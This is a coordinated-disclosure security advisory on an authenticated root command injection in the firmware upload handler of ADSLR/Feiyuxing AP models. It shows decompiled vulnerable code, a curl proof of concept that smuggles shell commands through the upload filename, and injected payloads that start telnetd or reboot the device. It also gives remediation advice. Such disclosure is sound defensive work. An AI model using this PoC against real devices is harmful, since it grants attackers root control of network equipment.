# Security Advisory — ADSLR / 飞鱼星 (Chengdu Feiyuxing) Wireless AP Firmware Upload Interface: Unauthenticated-to-Authenticated Root Command Injection via `filename` Parameter

**Report date**: 2026-11-08
**Reporter**: waterhunter2000-svg
**Disclosure intent**: private report, 90-day coordinated disclosure; full reproduction materials and patch verification available on request
**Note**: this is the English version of the original report (original in Chinese is provided alongside for completeness).

---

## 1. Affected Product

| Item | Detail |
|---|---|
| Vendor | Chengdu Feiyuxing Science & Technology Co., Ltd. (brands: 飞鱼星 / ADSLR) |
| Product | HV:MB5E / MB4P / MB8P / MB9E series wireless APs |
| Firmware source | Official "firmware recovery" package (MB4P V3.0, containing `MB4p/linux.bin`, 2023-10-27, OpenWrt Linux 4.4.198 / MIPS, plaintext FIT image → LZMA → ASCII cpio initramfs, 1316 files) |
| Related current firmware | AP offline upgrade package `b-mb4w315-260422-rf65b.bin` (2026-04-22, encrypted); G7 repeater `rd3r-sv1.0.1.260630.bin` (2026-06-30, encrypted); same source code line as this report |
| Component | `/var/html/webserver` (custom Web API binary, 406KB, MIPS, dynamically linked against libnvram/libcurl etc.) |

> Note: current shipping firmware is an encrypted container and cannot be analyzed directly; this report is based on the plaintext image inside the same product line's "firmware recovery" package. Due to hardware constraints the end-to-end on-device test was not completed (see section 6); the code path was confirmed line-by-line.

## 2. Vulnerability Overview

When processing **multipart/form-data firmware upload**, `webserver` takes the filename from
`Content-Disposition: form-data; name="file"; filename="..."`:

1. It only truncates at `/` and `\` (path-traversal prevention) and **does not validate shell metacharacters**;
2. Copies the name with unchecked `strcpy()` into a **128-byte** stack buffer;
3. Concatenates it into a shell command and executes `system()`.

A single quote in the filename therefore closes the quote in `echo 'cmd is: %s'` and injects arbitrary commands, executed as **root**.

## 3. Code Evidence

Decompiled upload handler of `webserver` (in-image address `0x004130c0`):

```c
/* 1) extract filename */
pcVar2 = strstr(pcVar15, "filename=");
pcVar15 = pcVar2 + 10;
pcVar2[9] = '\0';
pcVar2 = strchr(pcVar15, '"');
*pcVar2 = '\0';

/* 2) truncate at '/' and '\\' keeping the last segment */
do {
    pcVar2 = strchr(pcVar15, '\\');
    if (pcVar2 == NULL) {
        pcVar2 = strchr(pcVar15, '/');
        if (pcVar2 == NULL) break;
        *pcVar2 = '\0';
    } else {
        *pcVar2 = '\0';
    }
    pcVar15 = pcVar2 + 1;
} while (pcVar15 != NULL);

/* 3) unchecked copy + concatenate into shell */
strcpy(acStack_194, pcVar15);                                  /* acStack_194[128] */
sprintf(acStack_114, "echo 'cmd is: %s'>/tmp/wx", acStack_194);
system(acStack_114);                                            /* root execution */
```

This code sits in the firmware-upgrade handling path (adjacent CGI names in the string table: `ap_upgrade` / `manual_update`).

## 4. PoC (authenticated session)

```bash
# Constraint: filename must not contain '/' or '\' (truncated); use path-less commands
curl -s -X POST "http://<device IP>/ap_upgrade.cgi" \
  -H "Cookie: <admin session>" \
  -F 'file=@dummy.bin;filename=a'"'"';id>pwn;'"'"''
```

The device executes:

```sh
echo 'cmd is: a';id>pwn;''>/tmp/wx
```

`id` runs as root (reproduced in the lab: `uid=0 gid=0 groups=0`).

Equivalent payloads (all path-less):

```
a';telnetd;'
a';reboot;'
a';id>pwn;'
```

Additionally, `strcpy(acStack_194, pcVar15)` is unchecked: a filename longer than 127 bytes overflows the stack buffer (the function carries `__stack_chk_guard`, so at minimum a remotely-triggerable crash).

## 5. Impact

- An attacker holding web-management privileges executes arbitrary commands as **root** on the device (`webserver` runs as root);
- Enables config exfiltration, persistent backdoors, or use as an intranet pivot;
- The same `webserver` binary is used across the AP series (MB5E/MB4P/MB8P/MB9E) — identical exposure.

## 6. Verification Status (honest disclosure)

| Step | Status |
|---|---|
| Firmware acquisition & unpack | ✅ done (recovery package plaintext FIT → OpenWrt initramfs, 1316 files) |
| Code path confirmation | ✅ line-by-line (incl. decompilation at `0x004130c0`) |
| Injection semantics | ✅ replicated line-by-line from firmware code; executed under qemu-mipsel; confirmed root execution after single-quote closure |
| On-device end-to-end | ❌ not completed (no same-model hardware; M1 environment cannot run the vendor web stack) |

Decompiled snippets, image SHA-256, replicated PoC source and run logs are available on request.

## 7. Remediation Recommendations

1. Whitelist-validate the filename (`[A-Za-z0-9._-]`), or discard the client-supplied name and regenerate server-side;
2. Never concatenate request data into `system()` command lines; use an `execve()` argument array or strict shell-quoting;
3. Replace `strcpy` with `snprintf`/`strncpy` with return-value checks;
4. Audit the remaining `system()`/`popen()` sinks in `webserver` (23 sinks in this binary).

## 8. Contact

- Reporter: waterhunter2000-svg
- Further reproduction details and retest support available on request
